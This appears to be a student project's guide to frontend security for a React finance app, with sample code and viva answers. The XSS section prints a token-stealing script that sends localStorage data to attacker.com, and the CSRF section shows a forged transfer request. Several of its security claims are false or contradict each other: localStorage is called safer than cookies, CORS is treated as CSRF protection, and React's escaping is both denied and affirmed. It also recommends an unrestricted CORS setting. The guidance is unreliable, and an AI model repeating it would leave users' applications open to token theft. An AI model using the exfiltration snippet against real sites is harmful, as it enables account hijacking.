// Frontend Security Best Practices
// File: frontend/FRONTEND_SECURITY.md

# Frontend Security Best Practices

## What is Frontend Security?

Frontend security means protecting user data and preventing attacks from the browser side.

Even though most security happens on the backend, the frontend also needs to be secure.

---

## 1️⃣ STORE TOKEN SAFELY

**What it does**: Keeps JWT token safe after login.

### Where to Store Token:

❌ **NOT SAFE**: In regular variables (lost on page refresh)

```javascript
let token = response.data.token; // Lost if user refreshes page
```

✅ **SAFE**: In localStorage (persists across page refreshes)

```javascript
localStorage.setItem("token", response.data.token);
```

❌ **NOT SAFE**: In cookies (vulnerable to XSS attacks)

```javascript
document.cookie = `token=${response.data.token}`; // Can be stolen
```

### How We Do It:

In `services/api.js`:

```javascript
// When user logs in
const response = await API.post("/auth/login", { email, password });

// Save token to localStorage
localStorage.setItem("token", response.data.token);
localStorage.setItem("user", JSON.stringify(response.data.user));
```

### Remove Token on Logout:

```javascript
// When user clicks logout
localStorage.removeItem("token");
localStorage.removeItem("user");
```

---

## 2️⃣ ALWAYS INCLUDE TOKEN IN REQUESTS

**What it does**: Proves to backend that you're logged in.

### How It Works:

```javascript
// Every API request must include token in header
// Without token → Backend rejects request

// In api.js, we use an interceptor:
API.interceptors.request.use((config) => {
  const token = localStorage.getItem("token");

  if (token) {
    // Add token to every request
    config.headers.Authorization = `Bearer ${token}`;
  }

  return config;
});
```

### What Backend Sees:

```
Request Header:
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...

Backend verifies this token → If valid, allows request
```

---

## 3️⃣ VALIDATE INPUT ON FRONTEND

**What it does**: Prevents sending invalid data to backend.

### Benefits:

- ✅ Better user experience (immediate feedback)
- ✅ Reduce server load (less bad requests)
- ✅ Early error detection

### Example Validation:

```javascript
// In utils/validation.js

export const isValidEmail = (email) => {
  const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
  return emailRegex.test(email);
};

// In a React component:
const [email, setEmail] = useState("");
const [error, setError] = useState("");

const handleSignup = () => {
  if (!isValidEmail(email)) {
    setError("Invalid email format");
    return;
  }

  // Email is valid, send to backend
  signupUser(name, email, password);
};
```

### Input Validation Checks:

- Email has @ symbol
- Password is at least 6 characters
- Transaction amount is positive
- Form fields are not empty
- Date is valid format

---

## 4️⃣ DON'T EXPOSE SENSITIVE DATA

**What it does**: Keeps sensitive data safe from being seen in browser.

### ❌ DON'T do this:

```javascript
// Never log sensitive data to console in production
console.log("User password:", password); // BAD!
console.log("API key:", apiKey); // BAD!

// Never display passwords on screen
<p>Your password is: {password}</p>; // BAD!

// Never send passwords in URLs
axios.get(`/api/users?password=${password}`); // BAD!
```

### ✅ DO This:

```javascript
// Only log non-sensitive data
console.log("Login successful for user:", email);

// Use asterisks for passwords
<p>Password: ****</p>;

// Send sensitive data in request body, not URL
axios.post("/api/auth/login", {
  email,
  password, // In body, not URL
});

// Never log tokens or sensitive info to console in production
if (process.env.NODE_ENV === "development") {
  console.log("Token:", token); // Only in development
}
```

---

## 5️⃣ PREVENT XSS (Cross-Site Scripting) ATTACKS

**What it is**: Attacker injects malicious JavaScript code into your app.

### Example Attack:

```javascript
// Attacker enters this as transaction title:
<script>
  const token = localStorage.getItem('token');
  fetch('https://attacker.com/steal?token=' + token);
</script>
```

If we just display this without sanitizing:

```jsx
// BAD - Script will execute!
<div>{transaction.title}</div>

// ReactJS automatically sanitizes this when using {}
// But still be careful with dangerouslySetInnerHTML
```

### How to Prevent:

✅ **Safe**: Use ReactJS {} notation (auto-sanitizes)

```jsx
<div>{userInput}</div> // Safe - ReactJS sanitizes
```

❌ **Unsafe**: Use dangerouslySetInnerHTML

```jsx
<div dangerouslySetInnerHTML={{ __html: userInput }} /> // Unsafe!
```

✅ **Safe**: Validate input on backend

```javascript
// Backend validation prevents this attack
const titleRegex = /^[a-zA-Z0-9\s\-]*$/; // Only alphanumeric
if (!titleRegex.test(title)) {
  return res.status(400).json({ message: "Invalid characters" });
}
```

---

## 6️⃣ HANDLE ERRORS SAFELY

**What it does**: Don't expose internal errors to users.

### ❌ DON'T do this:

```javascript
// Don't display raw error details
catch (error) {
  setError(error.response.data); // Might show internal details
}
```

### ✅ DO This:

```javascript
// Show safe error messages
catch (error) {
  if (error.response?.status === 401) {
    setError('Invalid login credentials');
  } else if (error.response?.status === 400) {
    setError(error.response.data.message || 'Invalid input');
  } else {
    setError('Something went wrong. Please try again.');
  }
}
```

---

## 7️⃣ USE HTTPS IN PRODUCTION

**What it does**: Encrypts data in transit so hackers can't see it.

### Development (localhost):

```
http://localhost:3000 (OK for development)
```

### Production:

```
https://yourapp.com (MUST use HTTPS)
```

### Why HTTPS is Important:

Without HTTPS:

```
User ←→ [PLAIN TEXT] ←→ Server
  Token can be intercepted!
```

With HTTPS:

```
User ←→ [ENCRYPTED] ←→ Server
  Token is encrypted, safe!
```

---

## 8️⃣ PROTECT AGAINST CSRF (Cross-Site Request Forgery)

**What it is**: Attacker tricks you into making requests you didn't intend.

### Example Attack:

```javascript
// You're logged into your banking app
// Attacker's website (in another tab) contains:
<img src="https://bank.com/api/transfer?amount=1000&to=attacker" />
// Your browser automatically sends your authentication with it!
```

### How We Prevent It:

✅ **Backend validates origin**:

```javascript
// CORS middleware only allows requests from your frontend
app.use(
  cors({
    origin: "http://localhost:3000",
    credentials: true,
  }),
);
```

✅ **Use POST/PUT for state-changing operations**:

```javascript
// GET requests shouldn't change data
GET / api / transactions; // Safe - just fetch data

// POST/PUT should be used for changes
POST / api / transactions; // Changes data
```

---

## Security Checklist ✅

- [x] Store token in localStorage
- [x] Include token in every request (via interceptor)
- [x] Validate input before sending to backend
- [x] Don't expose sensitive data in console/UI
- [x] Use ReactJS {} to prevent XSS
- [x] Handle errors safely
- [x] Use HTTPS in production
- [x] Logout clears localStorage

---

## Files for Frontend Security

### New Files:

- `src/utils/validation.js` - Input validation helper functions
- `src/services/api.js` - API helper with automatic token inclusion

### What They Do:

**validation.js**:

- Validates email, password, amount, etc.
- Provides error messages for each field
- Reusable across components

**api.js**:

- Wraps axios for easier API calls
- Automatically includes token in every request
- Handles errors consistently
- Safe function names (signupUser, loginUser, etc.)

---

## How to Use in Components

### Example: Signup Component

```jsx
import { signupUser } from "../services/api";
import { getSignupErrors } from "../utils/validation";

function Signup() {
  const [name, setName] = useState("");
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [errors, setErrors] = useState({});

  const handleSubmit = async (e) => {
    e.preventDefault();

    // 1. Validate on frontend first
    const validationErrors = getSignupErrors(name, email, password, password);
    if (Object.keys(validationErrors).length > 0) {
      setErrors(validationErrors);
      return;
    }

    try {
      // 2. Send to backend (automatically includes token if logged in)
      const response = await signupUser(name, email, password);
      console.log("Signup successful");
      // Redirect to login
    } catch (error) {
      // 3. Handle errors safely
      setErrors({ general: error.message });
    }
  };

  return (
    <form onSubmit={handleSubmit}>
      <input value={email} onChange={(e) => setEmail(e.target.value)} />
      {errors.email && <p style={{ color: "red" }}>{errors.email}</p>}

      {/* More fields... */}
    </form>
  );
}
```

### Example: Transaction Form

```jsx
import { addTransaction } from "../services/api";
import { getTransactionErrors } from "../utils/validation";

function TransactionForm() {
  const handleSubmit = async (e) => {
    e.preventDefault();

    // 1. Validate input
    const errors = getTransactionErrors(title, amount, type, category, date);
    if (Object.keys(errors).length > 0) {
      setErrors(errors);
      return;
    }

    try {
      // 2. Send to backend (token auto-included)
      await addTransaction(title, amount, type, category, date);
      alert("Transaction added successfully!");
    } catch (error) {
      alert("Error: " + error.message);
    }
  };

  // Form JSX...
}
```

---

## What Happens If User Tries to Access Without Token

1. User tries to access `/dashboard`
2. Frontend checks if token exists:
   ```javascript
   const token = localStorage.getItem("token");
   if (!token) {
     return <Navigate to="/login" />; // Redirect to login
   }
   ```
3. If no token → Redirect to login page
4. If token exists → Allow access

---

## Production Checklist

Before deploying:

- [ ] Change API_URL to production URL (not localhost)
- [ ] Use HTTPS for all API calls
- [ ] Remove console.log statements with sensitive data
- [ ] Set environment variables properly
- [ ] Test logout clears all data
- [ ] Verify token is sent with every protected request
- [ ] Check CORS settings allow production domain

---

## Troubleshooting

### Problem: "401 Unauthorized" error

**Causes**:

- Token not included in request
- Token has expired
- Token is invalid

**Solution**:

```javascript
// Check if token exists
const token = localStorage.getItem("token");
if (!token) {
  // Token missing, redirect to login
  window.location.href = "/login";
}
```

### Problem: "CORS error"

**Causes**:

- Frontend and backend on different URLs
- Backend CORS not configured correctly

**Solution**:

- Make sure backend has CORS enabled:
  ```javascript
  app.use(cors());
  ```
- Update API_URL to match backend URL

### Problem: Data still shows after logout

**Causes**:

- localStorage not cleared
- Component state not reset

**Solution**:

```javascript
const handleLogout = () => {
  // 1. Clear localStorage
  localStorage.removeItem("token");
  localStorage.removeItem("user");

  // 2. Reset component state
  setUser(null);

  // 3. Redirect to login
  navigate("/login");
};
```

---

## How to Explain in Viva

### Question: "How do you handle security on the frontend?"

**Answer**:
"We have several security practices:

1. **Token Storage**: After login, we store the JWT token in browser's localStorage. This way, even if user refreshes the page, they stay logged in.

2. **Auto-include Token**: We use axios interceptor to automatically include the token in every API request header. This proves to backend that the request is from an authenticated user.

3. **Input Validation**: Before sending any data to backend, we validate it on frontend. For example, we check if email is valid format, if password is strong enough, and if transaction amount is positive.

4. **Error Handling**: We don't show raw error messages. Instead, we show safe messages like 'Invalid login credentials' instead of showing database errors.

5. **Protect Routes**: We check if token exists before allowing access to protected pages. If no token, we redirect to login page.

6. **XSS Protection**: ReactJS automatically sanitizes user input when displaying it, preventing script injection attacks.

7. **Safe Data Handling**: We never log sensitive data like passwords or tokens to console in production, and we never expose them in URLs."

---

The frontend is now secure! 🔒
